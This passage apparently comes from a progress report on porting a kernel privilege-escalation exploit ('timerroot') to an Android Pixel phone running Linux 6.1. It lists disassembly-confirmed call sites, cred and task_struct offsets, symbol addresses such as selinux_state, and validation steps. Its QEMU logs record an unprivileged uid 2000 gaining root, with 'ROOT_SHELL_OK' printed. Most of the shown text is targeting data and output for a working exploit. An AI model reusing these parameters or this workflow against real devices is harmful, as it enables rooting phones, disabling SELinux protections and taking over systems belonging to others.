  `0x16808c0` (5,677,278 B) / `0x16f4340` (5,676,406 B), 10,362 structs.
  Embedded config: `CONFIG_POSIX_CPU_TIMERS_TASK_WORK=y`,
  `CONFIG_ARM64_4K_PAGES=y` / `_16K_PAGES=y`,
  `CONFIG_GKI_DYNAMIC_TASK_STRUCT_SIZE=y`,
  `CONFIG_GKI_TASK_STRUCT_VENDOR_SIZE_MAX=1024`,
  `CONFIG_SECURITY_SAFESETID=y`, `CONFIG_SECURITY_LANDLOCK` not set.
  `vendor_boot` sets `android_arch_task_struct_size=784`.
- **F3** call sites, confirmed by disassembly:
  - 4K `timer_site = 0xffffffc008193564` (`do_timer_create` `bl
    kmem_cache_alloc` at `0xffffffc008193560`, `x0 =
    [0xffffffc00a2510a0]` = `posix_timers_cache`; `init_posix_timers`
    `mov w1, #0x108`), `copy_process_low21 = 0xaba90` (`dup_task_struct`
    `bl kmem_cache_alloc_node` at `0xffffffc0080aba8c`, `x0 =
    task_struct_cachep`).
  - 16K `timer_site = 0xffffc00008193670` (`bl` at `…9366c`, cache
    `0xffffc0000a33e0a0`), `copy_process_low21 = 0xaba00` (`bl` at
    `0xffffc000080ab9fc`, cache `0xffffc0000a315a10`).
- **F4** geometry: 6.1 family — `timer_alloc 0x108`, `timer_node_off 0x78`,
  `cred_req 0xb0` (`cred_init` `mov w1, #0xb0`) → `cred_alloc 0xc0`, 4-byte
  `usage` (`uid 0x4`, `euid 0x14`, caps `0x28`, security `0x78`, user `0x80`,
  user_ns `0x88`, ucounts `0x90`, group `0x98`), `sizeof(task_struct) 0x12c0`
  with `cred 0x838`, `alloc_req_off 0x10`, `fullcap 0x1ffffffffff`.
  `task_alloc_bytes` written as the factory `0x12c0` (matching the other 6.1
  Pixel confs; the phone's 784-byte extension → 0x15d0 is covered by the
  scan's `+0x310` arm and runtime slabinfo size).
- **F5** symbols (4K): `selinux_state 0xffffffc00a27d848` (preceded by
  `avc_latest_notif_update.notif_lock` at `-8`, BTF `enforcing` at bit 0),
  `panic_on_warn 0xffffffc00a02ac0c`, `root_user 0xffffffc00a0506c0`,
  `init_user_ns 0xffffffc00a050430`, `init_ucounts 0xffffffc00a051f48`,
  `init_groups 0xffffffc00a0519e0`. 16K: `0xffffc0000a373858`,
  `0xffffc0000a100c0c`, `0xffffc0000a1296c0`, `0xffffc0000a129430`,
  `0xffffc0000a12af48`, `0xffffc0000a12a9e0`. LSM registry
  `capability, selinux, safesetid, integrity`; only selinux contributes a
  cred blob → `selinux_blob_off = 0x0`.
- **F6** `validate_conf.py`: 0 errors on both (6/6 symbols, both call sites,
  `alloc_req_off 0x10` matches BTF); `--selfcheck`: 0 failures on both;
  `target` prints the profile; the 4K and 16K confs each refuse the other
  Image's page size/release; `tools/selftest/run.sh` passes.
- **F7–F11** QEMU against the factory Images, uid 2000, all gates first
  attempt (`timerroot-port/work/qemu/logs/mass-dp21-husky.json`):

  | profile | slabinfo | F8 ids | F9 | F10 | F11 |
  |---|---|---|---|---|---|
  | 4K | order 1, obj 264, 31/slab; task 4800, order 3 | a=263 f=261 n=1029 | recs=4096 kept=4096 | 512/512 | `resuid=0/0/2000` |
  | 16K | order 0, obj 264, 62/slab; task 4800, order 3 | a=263 f=261 n=1027 | recs=4096 kept=4096 | 512/512 | `resuid=0/0/2000` |

  Transcripts `6.1.176-…ab16799669.f11-pass.log` and `…-16k.f11-pass.log` show
  `runhigh: uid=2000 euid=2000 gid=2000`, `slab geometry confirmed by
  slabinfo`, `pcp reclaim go`, `child report uid=0 euid=0 … resuid=0/0/2000`
  and `ROOT_SHELL_OK`. F12–F16 need the device.
